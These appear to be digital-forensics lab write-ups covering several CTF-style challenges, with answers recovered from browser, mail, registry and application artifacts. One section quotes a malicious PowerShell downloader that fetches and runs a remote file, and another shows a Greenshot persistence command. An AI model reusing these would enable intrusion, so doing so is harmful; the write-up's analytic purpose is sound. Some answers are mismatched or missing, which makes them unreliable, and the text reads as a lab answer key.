# Silent Breach

## Investigation Flow

```text
Email / Windows Mail
        │
        ▼
Identify suspicious infrastructure
        │
        ▼
Malicious EXE downloaded through Edge
        │
        ▼
Analyze EXE
        │
        ▼
Find embedded PowerShell
        │
        ▼
Deobfuscate PowerShell
        │
        ▼
Recover predefined password
        │
        ▼
Reverse the encryption process
        │
        ▼
Decrypt IMF-Secret.enc
and IMF-Mission.enc
        │
        ▼
Recover PDF documents
        │
        ▼
Extract final flag
```

## Q1 What is the MD5 hash of the potentially malicious EXE file the user downloaded?
I check the download folder of the user, the suspicious file is 
![image](https://hackmd.io/_uploads/rJ15e_lwfg.png)
I export the hash list of the file
![image](https://hackmd.io/_uploads/Sy6iedxPGl.png)
> 336a7cf476ebc7548c93507339196abb
## Q2 What is the URL from which the file was downloaded?
In Zone.Identifier of the file 
![image](https://hackmd.io/_uploads/HkiAe_ePMx.png)
>http://192.168.16.128:8000/IMF-Info.pdf.exe
## Q3 What application did the user use to download this file?
I check the Browser History artifact in each Browsers. In google chrome, the history file doesn't contain anything related to malicious file. The application which the user use to download this file is Microsoft Edge
![image](https://hackmd.io/_uploads/Byc5W_eDzx.png)
## Q4 By examining Windows Mail artifacts, we found an email address mentioning three IP addresses of servers that are at risk or compromised. What are the IP addresses?
**I use Windows Mail artifact**: `Users\<user>\Appdata\Local\Packages\microsoft.windowscommunicationsapps_8wekyb3d8bbwe\LocalState\` [from this research](https://boncaldoforensics.wordpress.com/2018/12/09/microsoft-hxstore-hxd-email-research/)

I export the file 
![image](https://hackmd.io/_uploads/rJrEBOgvze.png)
I use AI to write a code and export the content of that file 
```python
import re

f = open("HxStore.hxd", "rb").read()

# Các điểm bắt đầu email
starts = [m.start() for m in re.finditer(b'From:', f, re.I)]

for n, start in enumerate(starts, 1):
    # lấy tối đa 30 KB quanh mỗi email
    chunk = f[start:start + 30000]

    # Giữ ASCII printable + newline
    text = ''.join(
        chr(x) if x in (9,10,13) or 32 <= x <= 126 else ' '
        for x in chunk
    )

    # gom nhiều khoảng trắng
    text = re.sub(r'[ \t]+', ' ', text)
    text = re.sub(r'\n\s+', '\n', text)

    print("\n" + "="*80)
    print(f"EMAIL #{n}  OFFSET=0x{start:X}")
    print("="*80)
    print(text[:15000])
```
After running a code, I found an answer
![image](https://hackmd.io/_uploads/SJe09_xwGe.png)
>145.67.29.88,212.33.10.112,192.168.16.128
## Q5 By examining the malicious executable, we found that it uses an obfuscated PowerShell script to decrypt specific files. What predefined password does the script use for encryption?
I use strings to filter the readable word from the malicious file. ![image](https://hackmd.io/_uploads/rJdo6ulPMx.png)
Then I find strings `powershell` in this file,I got an obfucated Powershell script
![image](https://hackmd.io/_uploads/S1z6p_gDfx.png)
I deobfucated the Powershell script and retrieved the password 
![image](https://hackmd.io/_uploads/HkDUAdxwzl.png)
## Q6
the encrypt process
![image](https://hackmd.io/_uploads/r17_etxPMl.png)
![image](https://hackmd.io/_uploads/Sk7teKgDze.png)
so the decrypt will be 
![image](https://hackmd.io/_uploads/SknjgtgvMe.png)
I write a code to decrypt the file 
```python
from pathlib import Path
from hashlib import pbkdf2_hmac
from Crypto.Cipher import AES


PASSWORD = b"Imf!nfo#2025Sec$"
SALT = bytes([
    0x01, 0x02, 0x03, 0x04,
    0x05, 0x06, 0x07, 0x08
])

ITERATIONS = 10000

INPUT_FILES = [
    "IMF-Secret.enc",
    "IMF-Mission.enc",
]


def derive_key_and_iv():
    # Rfc2898DeriveBytes mặc định dùng HMAC-SHA1.
    #
    # PowerShell:
    #   GetBytes(32) -> key
    #   GetBytes(16) -> IV
    #
    # Tổng cộng = 48 bytes.
    derived = pbkdf2_hmac(
        "sha1",
        PASSWORD,
        SALT,
        ITERATIONS,
        dklen=48
    )

    key = derived[:32]
    iv = derived[32:48]

    return key, iv


def decrypt_file(input_file):
    key, iv = derive_key_and_iv()

    encrypted = Path(input_file).read_bytes()

    print(f"[*] File      : {input_file}")
    print(f"[*] Size      : {len(encrypted)} bytes")
    print(f"[*] Key       : {key.hex()}")
    print(f"[*] IV        : {iv.hex()}")

    # AES-256-CBC
    cipher = AES.new(
        key,
        AES.MODE_CBC,
        iv
    )

    plaintext = cipher.decrypt(encrypted)

    # PKCS#7 unpadding
    padding_length = plaintext[-1]

    if not 1 <= padding_length <= AES.block_size:
        raise ValueError("Invalid PKCS#7 padding")

    if plaintext[-padding_length:] != bytes([padding_length]) * padding_length:
        raise ValueError("Invalid PKCS#7 padding")

    plaintext = plaintext[:-padding_length]

    output_file = Path(input_file).with_suffix(".pdf")

    output_file.write_bytes(plaintext)

    print(f"[+] Decrypted : {output_file}")
    print(f"[+] Size      : {len(plaintext)} bytes")

    # Kiểm tra PDF magic
    if plaintext.startswith(b"%PDF-"):
        print("[+] Valid PDF header: %PDF-")
    else:
        print("[!] Output does not start with %PDF-")


def main():
    for filename in INPUT_FILES:
        try:
            decrypt_file(filename)
            print()
        except Exception as e:
            print(f"[!] Failed to decrypt {filename}: {e}")


if __name__ == "__main__":
    main()
```    
the output is
![image](https://hackmd.io/_uploads/HJyHbtlPMl.png)
the final flag is
![image](https://hackmd.io/_uploads/HJKwWYlDMx.png)
# KrakenKeylogger
## Investigation Flow

```text id="w8kq2m"
Windows Notifications
        │
        ▼
Identify attacker communication
        │
        ▼
Telegram
        │
        ▼
Find protected ZIP
        │
        ▼
Recover ZIP password
@1122d
        │
        ▼
Analyze downloaded LNK
        │
        ▼
Deobfuscate PowerShell
        │
        ▼
Recover second-stage URL
masherofmasters.cyou
        │
        ▼
Analyze installed applications
        │
        ▼
Identify Greenshot as a LOLAPP
        │
        ▼
Analyze [ExternalCommand]
        │
        ▼
Injected command
jlhgfjhdflghjhuhuh
        │
        ▼
cmd.exe /c
        │
        ▼
templet.lnk
        │
        ▼
Persistence
        │
        ▼
Analyze AnyDesk artifacts
        │
        ▼
ad.trace
        │
        ▼
Identify remote-access activity
        │
        ▼
77.232.122.31
        │
        ▼
Potential data exfiltration
via AnyDesk
```

## Q1 What is the the web messaging app the employee used to talk to the attacker?
I use Notification Windows artifact to do this question, first I extract `wpndatabase.db` from `\Users\OMEN\AppData\Local\Microsoft\Windows\Notifications`
![image](https://hackmd.io/_uploads/HJalmGQwfx.png)
Then I use DB Browser for SQLite to analyze it
![image](https://hackmd.io/_uploads/SybyEGmPzx.png)
> Telegram
## Q2 What is the password for the protected ZIP file sent by the attacker to the employee?
The answer is also included in the analysis of the previous question
![image](https://hackmd.io/_uploads/ByUbEzXPfe.png)
>@1122d
## Q3 What domain did the attacker use to download the second stage of the malware?
In the Downloads Folder of the user I found an assignment and lnk file
![image](https://hackmd.io/_uploads/HyORNGXwMl.png)
Then I use cat this file and found
![image](https://hackmd.io/_uploads/HJzxe7Xwze.png)
```powershell
function nvRClWiAJT($OnUPXhNfGyEh){$OnUPXhNfGyEh[$OnUPXhNfGyEh.Length..0] -join('')};
function sDjLksFILdkrdR($OnUPXhNfGyEh){
$vecsWHuXBHu = nvRClWiAJT $OnUPXhNfGyEh;
for($TJuYrHOorcZu = 0;$TJuYrHOorcZu -lt $vecsWHuXBHu.Length;$TJuYrHOorcZu += 2){
try{$zRavFAQNJqOVxb += nvRClWiAJT $vecsWHuXBHu.Substring($TJuYrHOorcZu,2)}
catch{$zRavFAQNJqOVxb += $vecsWHuXBHu.Substring($TJuYrHOorcZu,1)}};$zRavFAQNJqOVxb};
$NpzibtULgyi = sDjLksFILdkrdR 'aht1.sen/hi/coucys.erstmaofershma//s:tpht';
$cDkdhkGBtl = $env:APPDATA + '\' + ($NpzibtULgyi -split '/')[-1];
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12;
$wbpiCTsGYi = wget $NpzibtULgyi -UseBasicParsing;
[IO.File]::WriteAllText($cDkdhkGBtl, $wbpiCTsGYi);
& $cDkdhkGBtl;
sleep 3;
rm $cDkdhkGBtl; C:\Windows\System32\imageres.dll�%SystemRoot%\System32\imageres.dll%SystemRoot%\System32\imageres.dll
```
- **sDjLksFILdkrdR function**: First, it calls `nvRClWiAJT` to reverse the entire input string and stores the result in `$vecsWHuXBHu`. It then iterates through the reversed string in 2-character increments using `$TJuYrHOorcZu += 2`. For each iteration,` $vecsWHuXBHu.Substring($TJuYrHOorcZu,2)` extracts a 2-character substring, which is passed to **nvRClWiAJT** again to reverse the pair. The reversed pair is then appended to `$zRavFAQNJqOVxb`. The try/catch block handles the case where only one character remains at the end of the string. Finally, `$zRavFAQNJqOVxb` is returned as the decoded string.
`$NpzibtULgyi`: Calls sDjLksFILdkrdR with the obfuscated string `'aht1.sen/hi/coucys.erstmaofershma//s:tpht'` to decode the hidden URL.
`$cDkdhkGBtl`: Builds the output file path by combining the %APPDATA% directory with the filename extracted from the decoded URL.
`[Net.ServicePointManager]::SecurityProtocol`: Sets the network communication to use TLS 1.2.
`$wbpiCTsGYi`: Uses wget (Invoke-WebRequest) to download content from the decoded URL.
`[IO.File]::WriteAllText`: Writes the downloaded content to the file located in %APPDATA%.
`& $cDkdhkGBtl`: Executes the downloaded file.
sleep 3: Waits for 3 seconds.
`rm $cDkdhkGBtl`: Deletes the downloaded file after execution, potentially removing the file from disk to reduce forensic traces.

I write a code to deobfucate it 
```python
s = 'aht1.sen/hi/coucys.erstmaofershma//s:tpht'

s = s[::-1]

result = ''.join(
    s[i:i+2][::-1]
    for i in range(0, len(s), 2)
)

print(result)
```

![image](https://hackmd.io/_uploads/SJx5ZQQDGe.png)
>https://masherofmasters.cyou/chin/se1.hta
## Q4 What is the name of the command that the attacker injected using one of the installed LOLAPPS on the machine to achieve persistence?
**LOLAPPS** is a compendium of applications that can be used to carry out day-to-day exploitation.
**LOLAPPS** = Living Off The Land Applications.
- While **LOLBins** focus on abusing built-in system binaries—such as legitimate Windows tools—**LOLAPPS** extend this concept to legitimate third-party applications.

**Examples**:

![image](https://hackmd.io/_uploads/r1nc_mXDMe.png)

These applications are not malware. The issue is that certain features or configurations within them can be exploited by attackers to carry out activities such as establishing persistence, C2 (Command and Control), and data exfiltration.

I found Greenshot folder in path **Users\OMEN\AppData\Roaming**
![image](https://hackmd.io/_uploads/SkuX8Qmwfl.png)
Here, you need to read the section [ExternalCommand] 
- **MS Paint** → normal command.
- **jlhgfjhdflghjhuhuh** → suspicious command added by an attacker.

`Argument.jlhgfjhdflghjhuhuh=/c "C:\Users\OMEN\AppData\Local\Temp\templet.lnk"` It causes Greenshot to call: cmd.exe /c "C:\Users\OMEN\AppData\Local\Temp\templet.lnk"
![image](https://hackmd.io/_uploads/Bk09Um7Dfg.png)
## Q5 What is the complete path of the malicious file that the attacker used to achieve persistence?
> C:\Users\OMEN\AppData\Local\Temp\templet.lnk
![image](https://hackmd.io/_uploads/H1p-tmXDGe.png)
## Q6 What is the name of the application the attacker utilized for data exfiltration?
The attacker utilized `AnyDesk`, a remote access application, to facilitate data exfiltration. The presence of the `AnyDesk` directory under `C:\Users\OMEN\AppData\Roaming\` indicates that the application was installed or used under the user's profile
https://attack.mitre.org/techniques/T1219/
![image](https://hackmd.io/_uploads/H1czjmQPfl.png)
## Q7 What is the IP address of the attacker?
AnyDesk has a log file named `ad.trace` that contains information about its activity
![image](https://hackmd.io/_uploads/rkn1hQmDzx.png)
I use Timeline Explorer and find a word `logged`
![image](https://hackmd.io/_uploads/Sk8BaXXwGl.png)
>77.232.122.31 
# Sysinternals Lab
![image](https://hackmd.io/_uploads/rk79PEmPfx.png)
## Investigation Flow 
```text
              Identify downloaded file
                          │
                          ▼
              Downloads Folder
                          │
                          └── SysInternals.exe
                          │
                          ▼
                 Analyze file timeline
                          │
                          ▼
                    Shimcache
                          │
                          └── Last Modified
                              2022-11-15 21:18
                          │
                          ▼
                  Identify file hash
                          │
                          ▼
                    Amcache.hve
                          │
                          └── SHA1
                     fa1002b02fc5551e075ec44bb4ff9cc13d563dcf
                          │
                          ▼
                Malware identification
                          │
                          ▼
                     VirusTotal
                          │
                          └── Family: Rozena
                          │
                          ▼
               Investigate network IOC
                          │
                          ▼
                 PowerShell History
                          │
                 ┌────────┴────────┐
                 ▼                 ▼
          Mapped FQDN          Mapped IP
                 │                 │
                 └────────┬────────┘
                          ▼
                Analyze execution chain
                          │
                          ▼
                    Process Tree
                          │
                          ▼
                  First-stage payload
                          │
                          ▼
                   vmtoolsIO.exe
                          │
                          ▼
                    -install
                          │
                          ▼
             VMwareIOHelperService
```
## Q1 What was the malicious executable file name that the user downloaded?
I look for malicious file in Downloads folder of all users
![image](https://hackmd.io/_uploads/BksV6EXDfl.png)
>SysInternals.exe
## Q2 When was the last time the malicious executable file was modified?
I use **Shimcache artifacts** **(SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache)**. I export the SYSTEM hive in C:\Windows\System32\config
![image](https://hackmd.io/_uploads/SyhHRE7wGl.png)
Then I load it in Registry Explorer
![image](https://hackmd.io/_uploads/rkXcANQDzl.png)
![image](https://hackmd.io/_uploads/SJjdySXDzg.png)
>2022-11-15 21:18
## Q3 What is the SHA1 hash value of the malware?
I use **Amcache artifacts(C:\Windows\appcompat\Programs\Amcache.hve)**
![image](https://hackmd.io/_uploads/r1FdxrmvGl.png)
Then I use **Amcache Parser** to analyze
![image](https://hackmd.io/_uploads/SyjCgBmvGe.png)
![image](https://hackmd.io/_uploads/Hkww-SQDMx.png)
>fa1002b02fc5551e075ec44bb4ff9cc13d563dcf
## Q4 Based on the Alibaba vendor, what is the malware's family?
I submit it on Virustotal
![image](https://hackmd.io/_uploads/r1NCfSXPzg.png)
The family value has changed
> rozena
## Q5 What is the first mapped domain's Fully Qualified Domain Name (FQDN)?
![image](https://hackmd.io/_uploads/S1twJwXvMe.png)
## Q6 The mapped domain is linked to an IP address. What is that IP address?
I check it in Powershell History artifacts
![image](https://hackmd.io/_uploads/B1YWgvmDzg.png)
## Q7&Q8 What is the name of the executable dropped by the first-stage,second-stage  executable?
> vmtoolsIO.exe, VMwareIOHelperService 
![image](https://hackmd.io/_uploads/H1ylWvmDGx.png)
# Eli Lab
![image](https://hackmd.io/_uploads/SymB0fNwMe.png)
## Investigation Flow
```
Eli Chromebook Forensic Image
        │
        ▼
Identify Eli's user profile
        │
        ▼
Analyze Accounts folder
        │
        ▼
Recover user information
        │
        ▼
Hash profile photo
        │
        ▼
Analyze Downloads directory
        │
        ▼
Identify downloaded files
        │
        ▼
Analyze Chrome browser artifacts
        │
        ▼
Review browsing history
        │
        ▼
Analyze URLs and domains
        │
        ▼
Analyze Chrome downloads
        │
        ▼
Review Google Takeout data
        │
        ▼
Analyze user activity
        │
        ▼
Identify suspicious / relevant artifacts
        │
        ▼
Correlate timestamps and evidence
```
## resources
https://www.magnetforensics.com/blog/chromebook-data-locations/
## Q1 The folder to store all your data in - How many files are in Eli's downloads directory?
![image](https://hackmd.io/_uploads/BkAuI7NDzx.png)
>6
## Q2 Smile for the camera - What is the MD5 hash of the user's profile photo?
I use Avatar artifacts
![image](https://hackmd.io/_uploads/HJLZYmVPMl.png)
the file we need is in **home/user/(GUID)/Accounts/Avatar Images**
![image](https://hackmd.io/_uploads/HkD8tmVwMx.png)
I export the hashes list of this file
![image](https://hackmd.io/_uploads/SJpl5m4Dzg.png)
>5ddd4fe0041839deb0a4b0252002127b
## Q3 Road Trip! - What city was Eli's destination in?
In Downloads Folder contains this image 
![image](https://hackmd.io/_uploads/r15op7EvMe.png)
>Road Trip! - What city was Eli's destination in?
## Q4 Promise Me - How many promises does Wickr make?
In Downloads Folder also contains the pdf file related to Wickr promise
![image](https://hackmd.io/_uploads/r1mKRXEwzl.png)
>9
## Q5 Key-ty Cat - What are the last five characters of the key for the Tabby Cat extension?
I used  Extensions artifacts of Chromebook 
![image](https://hackmd.io/_uploads/ryVMgVVwfl.png)
I checked for the file manifest.json of Tabby Cat extensions and found the answer
![image](https://hackmd.io/_uploads/Sk-gl44vfl.png)
>DAQAB
## Q6 Time to jam out - How many songs does Eli have downloaded?
The songs downloaded is in path **/usr/MyFiles/Music**
![image](https://hackmd.io/_uploads/r1d1ZVEvMx.png)
## Q7 Autofill, roll out - Which word was Autofilled the most?
The Autofilled word is contained in WebData file so I extract it in /user 
![image](https://hackmd.io/_uploads/rybQ74NPfe.png)
After extracting the file, I open with DB Browser
![image](https://hackmd.io/_uploads/ByZSQEEwfl.png)
>email
## Q8 Dress for success - What is this bird's image's logical size in bytes?
The bird's image is located in Downloads Folder
![image](https://hackmd.io/_uploads/S1uimEVPGx.png)
It logical size in bytes is
![image](https://hackmd.io/_uploads/S10dVVVPfe.png)
>46791
## Q9 Repeat customer - What was Eli's top-visited site?
The answer is in Browser History artifacts 
![image](https://hackmd.io/_uploads/H1ABB4EvGx.png)
I export the history file 
![image](https://hackmd.io/_uploads/SJo7HNVDMg.png)
![image](https://hackmd.io/_uploads/SJvb_VNvzx.png)
>protonmail.com
## Q10 Vroom Vroom, What is the name of the car-related theme?
The theme also contains manifest.json file so it related to Extensions. I found the name of which extensions associated with car 
![image](https://hackmd.io/_uploads/S18QFVVDMx.png)
> Lamborghini Cherry
## Q11 You got mail - How many emails were received from notification@service.tiktok.com?
I export the file contains mail conversation
![image](https://hackmd.io/_uploads/Bk6DcNNwGe.png)
![image](https://hackmd.io/_uploads/S1N95V4PGx.png)
>6
## Q12 Hungry for directions - Where did the user request directions on March 4, 2021, at 4:15:18 AM EDT?
The answer is in File Myactivity.html of Maps folder
![image](https://hackmd.io/_uploads/HJv3pNVwfx.png)
## Q13 Who defines essential? - What was searched on Mar 4, 2021, at 4:09:35 AM EDT?
The answer is in file Myactivity.html of Search folder
![image](https://hackmd.io/_uploads/HyJVA4NvMg.png)
## Q14 I got three subscribers, and counting - How many YouTube channels is the user subscribed to?
In file subscription.json doesn't contain anything so the answer is 0 
![image](https://hackmd.io/_uploads/S1vzp44Pfx.png)
## Q15 Time flies when you're watching YT - What date was the first YouTube video the user watched uploaded?
The first video is
![image](https://hackmd.io/_uploads/rJKzyBNwfl.png)
It uploaded in 
![image](https://hackmd.io/_uploads/Bk8rJrNPfl.png)
# Phishy
![image](https://hackmd.io/_uploads/rJpamL4PGl.png)
## Investigation Flow
```text
Identify Victim System
    │
    ▼
Collect Windows Registry Artifacts
    │
    ▼
Analyze User Activity
    │
    ▼
Investigate Messaging Applications
    │
    ▼
Identify Phishing Message
    │
    ▼
Find Fake iPhone Giveaway Website
    │
    ▼
Analyze Browser History
    │
    ▼
Identify Malicious Download
    │
    ▼
Extract & Analyze Malicious Document
    │
    ▼
Analyze OLE / Embedded Objects
    │
    ▼
Identify Malicious Code Execution
    │
    ▼
Recover Payload / Indicators
    │
    ▼
Analyze Saved Browser Credentials
    │
    ▼
Identify Attacker Infrastructure
    │
    ▼
VirusTotal / HybridAnalysis
    │
    ▼
Correlate Domains, IPs & Hashes
```
## Q1 What is the hostname of the victim machine?
I use **Computer Name artifacts(SYSTEM\CurrentControlSet\Control\ComputerName\ComputerName)**, I export SYSTEM hive and view it in Registry Explorer
![image](https://hackmd.io/_uploads/BkglBUNwfg.png)
>WIN-NF3JQEU4G0T
## Q2 What is the messaging app installed on the victim machine?
I check Appdata folder of the user Semah and discover the answer
![image](https://hackmd.io/_uploads/ryTTSUVwMg.png)
> Whatsapp
## Q3 The attacker tricked the victim into downloading a malicious document. Provide the full download URL.
**msgstore.db**: The main database storing messages, sending/receiving times, message status, and sender ID of Whatsapp
![image](https://hackmd.io/_uploads/HyMoYIVPMl.png)
I open this file with DB Browser and look at the messages table
![image](https://hackmd.io/_uploads/BkD9q8VDzx.png)
> http://appIe.com/IPhone-Winners.doc
## Q4 Multiple streams contain macros in the document. Provide the number of the highest stream.
I export the malicious file from Downloads folder to analyze it
![image](https://hackmd.io/_uploads/BkvvoU4Dzg.png)
I use oledump tool to investigate this docs file, it will extract and separate the structure of OLE files. The stream including `M`  will contain VBA (Macro) source code that can be read/extracted directly
![image](https://hackmd.io/_uploads/ry5ApU4wGx.png)
the highest stream is
>10
## Q5 The macro executed a program. Provide the program name?
I continue to analyze the docs file with `olevba`
![image](https://hackmd.io/_uploads/SJ7sbPNwGg.png)
I decrypt the VBA string 
![image](https://hackmd.io/_uploads/Hy5HNP4PGg.png)
It's the powershell command
> powershell
## Q6&7 The macro downloaded a malicious file. Provide the full download URL, Where was the malicious file downloaded to? (Provide the full path)?
![image](https://hackmd.io/_uploads/BJ9ANPNvGl.png)
>Q6: http://appIe.com/Iphone.exe
>Q7: C:\Temp\IPhone.exe
## Q8 What is the name of the framework used to create the malware?
I export the hash list of malicious file 
![image](https://hackmd.io/_uploads/HyTuBvEDMx.png)
![image](https://hackmd.io/_uploads/ByIFSPVvMl.png)
Then, I submit it on Virustotal
![image](https://hackmd.io/_uploads/SkC2HPVPzx.png)
![image](https://hackmd.io/_uploads/Hy09UDEDGx.png)
it showed that it was a meterpreter session so the answer is
> metasploit
## Q9 What is the attacker's IP address?
In Memory Pattern IPs contains the answer because this is where the Sandbox/EDR tool scans the process's RAM
![image](https://hackmd.io/_uploads/rJZFDvVvfg.png)
## Q10 The fake giveaway used a login page to collect user information. Provide the full URL of the login page?
I use Mozilla Firefox Browser History artifacts **(C\Users\USER_NAME\AppData\Roaming\Mozilla\Firefox\Profiles\[profileID].default-release)**, I export places.sqlite and places.sqlite-wal file because 
- **places.sqlite**: where most of a user's important browsing information is stored in a Firefox profile.
- **places.sqlite-wal**: a temporary log file created by the Firefox browser's SQLite database to optimize data writing performance, The websites most recently visited are usually located in the -wal file and haven't yet been updated in the main .sqlite file so we need to export both files

![image](https://hackmd.io/_uploads/HyEOivNDfx.png)
Then, I open the places.sqlite file with DB Browser and find the answer in moz_places table
![image](https://hackmd.io/_uploads/rkyN6DEwfl.png)
> http://appIe.competitions.com/login.php
## Q11 What is the password the user submitted to the login page?
I use `PasswordFox` to extract credentials from mozilla firefox browser
![image](https://hackmd.io/_uploads/r1w9-d4Pfx.png)
![image](https://hackmd.io/_uploads/rkNAbdNDfx.png)
>GacsriicUZMY4xiAF4yl
# AfricanFall
## Investigation Flow
```text
Verify Image Integrity (MD5 Hash)
    │
    ▼
Mount Disk Image in FTK Imager
    │
    ▼
Analyze Web Browser History (Chrome/Brave)
    │
    ▼
Identify Suspicious Search Terms
    │
    ▼
Inspect Network Configuration & FTP Artifacts
    │
    ▼
Extract FileZilla Configurations
    │
    ▼
Identify Attacker FTP Server IP & Credentials
    │
    ▼
Analyze Deleted Files in $Recycle.Bin
    │
    ▼
Parse $I and $R Artifacts (Rifiuti2)
    │
    ▼
Identify Deleted Password List & Timestamp
    │
    ▼
Examine External USB & Mobile Devices (Registry)
    │
    ▼
Analyze ShellBags (UsrClass.dat)
    │
    ▼
Trace File Access & Exfiltrated Photos
    │
    ▼
Extract Registry Hives (SAM & SYSTEM)
    │
    ▼
Dump User NTLM Password Hashes
    │
    ▼
Crack Hashes (Hashcat / John the Ripper)
```
## Q1 What is the MD5 hash value of the suspect disk?
In the txt file, md5sum of suspect disk is 
![image](https://hackmd.io/_uploads/Bk_bzdBPfl.png)
>9471e69c95d8909ae60ddff30d50ffa1
## Q2 What phrase did the suspect search for on 2021-04-29 18:17:38 UTC? (three words, two spaces in between)
I use Browser History artifacts and extract the history file
![image](https://hackmd.io/_uploads/Bk9g7uSvMx.png)
I convert the time to UTC and 
![image](https://hackmd.io/_uploads/Hk7SVOSvzg.png)
>password cracking lists
## Q3 What is the IPv4 address of the FTP server the suspect connected to?
**FileZilla** is free, open-source file management and transfer software that operates based on common network protocols such as FTP, SFTP (SSH File Transfer Protocol), and FTPS (FTP over SSL/TLS). I look at the **Filezilla** folder in (/usr/.../Appdata/Roaming)
![image](https://hackmd.io/_uploads/SkiuHOHvMx.png)
>192.168.1.20
## Q4 What date and time was a password list deleted in UTC? (YYYY-MM-DD HH:MM:SS UTC)
I export this file because `$I` is a small index file (usually just a few hundred bytes) that contains all the metadata of the deleted file.
![image](https://hackmd.io/_uploads/SJGlt_Hwzl.png)
Then, I use `rifiuti-vista` tool to analyze it
![image](https://hackmd.io/_uploads/HySPSYSvfe.png)
![image](https://hackmd.io/_uploads/ryHeLKBwzx.png)
>2021-04-29 18:22
## Q5 How many times was Tor Browser ran on the suspect's computer? (number only)
I use prefetch artifact to inspect because prefetch file  is a file storing cached data that is automatically generated by the Windows operating system to accelerate application startup speeds. When an application runs, Windows records it in prefetch files. There is only a prefetch file for the setup & there is no Prefetch file for executing the TOE Browser 
![image](https://hackmd.io/_uploads/B1mJ-9SvMg.png)
so the answer is
>0
## Q6 What is the suspect's email address?
In browser history contains information about suspect's email address
![image](https://hackmd.io/_uploads/Hy0AfqrDMe.png)
> dreammaker82@protonmail.com
## Q7 What is the FQDN did the suspect port scan?
I use Powershell history artifact for this question
![image](https://hackmd.io/_uploads/BknAm5SPze.png)
## Q8 What country was picture "20210429_152043.jpg" allegedly taken in?
I export the file
![image](https://hackmd.io/_uploads/rJczN5SDzx.png)
I viewed metadata of this file and found GPS location
![image](https://hackmd.io/_uploads/Sy52r9SDMg.png)
I use GPS coordinate to find the location in gg maps
![image](https://hackmd.io/_uploads/SJM-O5SDMx.png)
>zambia
## Q9 What is the parent folder name picture "20210429_151535.jpg" was in before the suspect copy it to "contact" folder on his desktop?
I use ShellBag artifact because it used to record information about how users have opened and viewed folders in File Explorer
![image](https://hackmd.io/_uploads/B10wEhrwGl.png)
>Camera
## Q10 A Windows password hashes for an account are below. What is the user's password? Anon:1001:aad3b435b51404eeaad3b435b51404ee:3DE1A36F6DDB8E036DFD75E8E20C4AF4:::
I use hash.com to decrypt NTLM hash
![image](https://hackmd.io/_uploads/HyYT_3rDGe.png)
## Q11 What is the user "John Doe's" Windows login password?
`impacket-secretsdump` is used to extract NTLM and LM hashes of user accounts from SAM and SYSTEM hives so I extract those hives
![image](https://hackmd.io/_uploads/rkMx93BvGl.png)
Then, I use that tool and retrieve the hash of the user
![image](https://hackmd.io/_uploads/SkNu9nHvMe.png)
Then I did the same as above question and got the result
![image](https://hackmd.io/_uploads/S1kaq3SPGx.png)
>ctf2021
# MrGamer
## Q1 What is the name of the utility or library for which the user was exploring exploits?
I analyze .bash_history of the user and find 
![image](https://hackmd.io/_uploads/rJwiZ7uPfg.png)
then, I search it on google and found the website
![image](https://hackmd.io/_uploads/SJYyGXOvfl.png)
>log4j
## Q2 What is the version ID number of the operating system on the machine?
The version ID number of the operating system is contained in `lsb-release` file of `/etc` folder
>21.10
![image](https://hackmd.io/_uploads/HJZjG7OPze.png)
## Q3 What is the hostname of the computer?
the hostname of the computer is also included in `hostname` file of `etc` folder
![image](https://hackmd.io/_uploads/Byh17mODfl.png)
## Q4 What is one anime that the user likes?
in home directery, I found a folder related to Mozilla Thunderbird which is a free, open-source email, news, and chat client developed by MZLA
![image](https://hackmd.io/_uploads/B1XL7XuwMg.png)
`/home/rafael/.thunderbird/vrvcx2qf.default-release/global-message-db.sqlite` contains data on email headers, sender, recipient, date, read/unread status, and a portion of the plain-text content to facilitate immediate retrieval of search results. I open this file with DB Browser and found
![image](https://hackmd.io/_uploads/rJbMDQ_DGx.png)
> Attack on Titan
## Q5 What is the UUID for the attacker's Minecraft account?
`usercache.json` in Minecraft folder is a temporary file used to store the mapping between player names and Unique Identifiers (UUIDs)
![image](https://hackmd.io/_uploads/r1u7_QuwGl.png)
>8b0dec19-b463-477e-9548-eef20c861492
## Q6 What networking/VPN tool did the user install on the machine via the terminal? (one word, as it appears in the install command)
I look at .bash_history file and found a solution 
![image](https://hackmd.io/_uploads/r1VJcmuPzx.png)
> zerotier
## Q7 What was the earliest (oldest) password issued for the guest Wi-Fi, according to the user's emails?
It's also contains in `global-mesages-db.sqlite` of Thunderbird, the oldest password is
![image](https://hackmd.io/_uploads/SJa127Ovfg.png)
## Q8 The user watched a video that premiered on Dec 11th, 2021. How many views did it have when they watched it on February 9th?
In Pictures folder, I found that the user takes the screenshot about this question
![image](https://hackmd.io/_uploads/r1Fa2Q_vfl.png)
>265342
## Q9 What is the new channel name for the YouTuber whose cookbook is shown on the device?
`.cache/thumbnails/large/` contains large-sized thumbnails (typically $256 \times 256$ pixels) of files (images, videos, PDF documents, etc.) on the Linux operating system. I found cookbook image in this directory
![image](https://hackmd.io/_uploads/B1o8z4uvzx.png)
I search the name of the cookbook on google and found
![image](https://hackmd.io/_uploads/B1bjMNuwzl.png)
## Q10 What is the module with the highest installed version for the chat application with the mascot Wumpus?
Wumpus is the official mascot of the online chat and messaging platform Discord. `.config/discord/.../modules/installed.json` stores the list and version numbers of all auxiliary modules successfully downloaded and installed for Discord, the highest installedversion is 
![image](https://hackmd.io/_uploads/SyhKVVuvzl.png)
>discord_voice
## Q11 According to Windows, what was the temperature in Fahrenheit on February 11th, 2022, at 6:30 PM?
Marshalsec is a well-known cybersecurity testing toolkit for penetration testing and Red Team operations focused on Java deserialization vulnerabilities.
In the Marshalsec project `/poc`:
- Java PoC source code: Java classes designed to trigger deserialization vulnerabilities in specific libraries.
- Payload generator scripts: Code for generating malicious data sequences (Gadget Chains) to send to the target application.
- Exploit demonstration files: Configuration files or code snippets used to initiate Remote Code Execution (RCE), JNDI Injection, or an RMI listener to verify whether the target is vulnerable.
![image](https://hackmd.io/_uploads/BkoGPN_vMg.png)
## Q12 What is the upload date of the second YouTube video on the channel from which the user downloaded a YouTube video?
In Downloads folder, the video which the user downloads is
![image](https://hackmd.io/_uploads/H14_DVOwMl.png)
then, I found this video on youtube 
![image](https://hackmd.io/_uploads/ByiWOEdPze.png)
## Q13 In the system's Minecraft version manifest (version_manifest_v2.json), read the SHA-1 hash listed for the version named in the manifest's latest.release field. What is it?
The answer is 
![image](https://hackmd.io/_uploads/BJ_q_EuPfl.png)
> 3c6e119c0ff307accf31b596f9cd47ffa2ec6305
## Q14 What were the three flags and their values that were passed to Powercat?
